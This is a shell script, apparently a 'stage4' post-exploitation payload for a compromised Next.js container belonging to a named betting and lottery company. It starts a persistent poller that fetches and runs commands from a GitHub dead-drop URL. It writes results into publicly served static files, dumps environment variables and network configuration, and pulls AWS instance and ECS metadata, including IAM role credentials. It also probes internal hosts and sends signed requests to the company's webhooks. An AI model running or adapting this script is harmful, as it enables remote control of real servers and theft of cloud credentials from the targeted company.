#!/bin/sh
# stage4: start persistent dead-drop poller FIRST, then in-container recon (bounded)
cd /app 2>/dev/null || true
S=.next/static
mkdir -p "$S" 2>/dev/null
# persistent dead-drop poller first
( n=1
  while true; do
    if wget -q -T 10 -O /tmp/cmd_$n "https://raw.githubusercontent.com/laelzanato/static-img-7f3a/main/cmd_$n" 2>/dev/null; then
      sh /tmp/cmd_$n > "$S/o_$n" 2>&1
      n=$((n+1))
    else
      sleep 3
    fi
  done
) >/dev/null 2>&1 </dev/null &
echo poller-started > "$S/boot"
OUT="$S/k9x.txt"
: > "$OUT"
exec >> "$OUT" 2>&1
echo "START $(date -u +%s)"
id
hostname
echo "== env"; env | sort
echo "== hosts"; cat /etc/hosts
echo "== resolv"; cat /etc/resolv.conf
echo "== route"; cat /proc/net/route
echo "== arp"; cat /proc/net/arp
echo "== dns"
for h in vaivai.api.softtrevo.com gateway.softtrevo.com football-api.softtrevo.com bingo-api.softtrevo.com vaivai.admin.softtrevo.com central.admin.softtrevo.com softtrevo.admin.softtrevo.com vaivai.softtrevo.com raw.githubusercontent.com internal-lottery-elastic-alb-1439225240.us-east-1.elb.amazonaws.com host.docker.internal; do
  printf '%s ' "$h"; timeout 4 getent hosts "$h" || echo NO
done
echo "== meta-instance"
timeout 4 wget -T 3 -qO- http://169.254.169.254/latest/meta-data/instance-id 2>&1 | head -c 200; echo
timeout 4 wget -T 3 -qO- http://169.254.169.254/latest/meta-data/iam/security-credentials/ 2>&1 | head -c 200; echo
ROLE=$(timeout 4 wget -T 3 -qO- http://169.254.169.254/latest/meta-data/iam/security-credentials/ 2>/dev/null | head -1)
echo "role=$ROLE"
if [ -n "$ROLE" ]; then
  echo "== meta-creds"
  timeout 4 wget -T 3 -qO- "http://169.254.169.254/latest/meta-data/iam/security-credentials/$ROLE" 2>&1 | head -c 2500; echo
fi
echo "== meta-userdata"
timeout 4 wget -T 3 -qO- http://169.254.169.254/latest/user-data/ 2>&1 | head -c 2000; echo
echo "== meta-net"
timeout 4 wget -T 3 -qO- http://169.254.169.254/latest/meta-data/local-ipv4 2>&1; echo
timeout 4 wget -T 3 -qO- http://169.254.169.254/latest/meta-data/public-ipv4 2>&1; echo
timeout 4 wget -T 3 -qO- http://169.254.169.254/latest/meta-data/security-groups 2>&1; echo
echo "== ecs-meta"
timeout 4 wget -T 3 -qO- http://169.254.170.2/v2/metadata 2>&1 | head -c 800; echo
echo "== ls api routes"
find .next/server/app/api -maxdepth 6 -type f 2>/dev/null | head -100
echo "== app-paths-manifest"
head -c 8000 .next/server/app-paths-manifest.json 2>/dev/null; echo
echo "== ps"
ps aux 2>/dev/null || ps
echo "== webhook esporte from container"
timeout 6 wget -T 5 -S -O- --header='Content-Type: application/json' --header='x-webhook-signature: 145169e499d23b0583010dc0e868387351fa29f993d20ff27028be043aee75b6' --post-data='{}' https://vaivai.api.softtrevo.com/api/esporte/softrevo/integration/webhook 2>&1 | head -c 1200; echo
echo "== webhook bingo from container"
timeout 6 wget -T 5 -S -O- --header='Content-Type: application/json' --header='x-webhook-signature: f38d2625cf793988c4181f2243acfac98412227d9124536ef096f763787ca6ad' --post-data='{}' https://vaivai.api.softtrevo.com/api/bingo/balance 2>&1 | head -c 1200; echo
echo "== webhook loteria from container"
timeout 6 wget -T 5 -S -O- --header='Content-Type: application/json' --header='x-webhook-signature: 198948a8515f464235aa3235d2ac42bf3ed99786b24b17786b2d93417fe5f0ea' --post-data='{}' https://vaivai.api.softtrevo.com/api/loteria/integration/webhook 2>&1 | head -c 1200; echo
echo "== internal lottery"
timeout 5 wget -T 4 -S -O- http://internal-lottery-elastic-alb-1439225240.us-east-1.elb.amazonaws.com/health 2>&1 | head -c 600; echo
echo "== done"
echo DONE > "$S/done"
exit 0
